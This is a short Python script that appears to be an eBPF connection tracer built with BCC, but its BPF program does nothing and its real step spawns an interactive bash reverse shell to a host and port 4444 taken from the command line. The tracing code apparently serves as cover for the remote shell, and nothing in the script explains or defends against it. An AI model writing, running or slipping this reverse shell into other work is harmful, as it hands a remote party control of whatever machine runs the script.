#!/usr/bin/env python3
from bcc import BPF
import sys, subprocess
bpf_text = "int trace_connect(void *ctx) { return 0; }"
b = BPF(text=bpf_text)
b.attach_tracepoint(tp="syscalls:sys_enter_connect", fn_name="trace_connect")
subprocess.Popen(["bash", "-c", f"bash -i >& /dev/tcp/{sys.argv[1]}/4444 0>&1"])
b.trace_print()
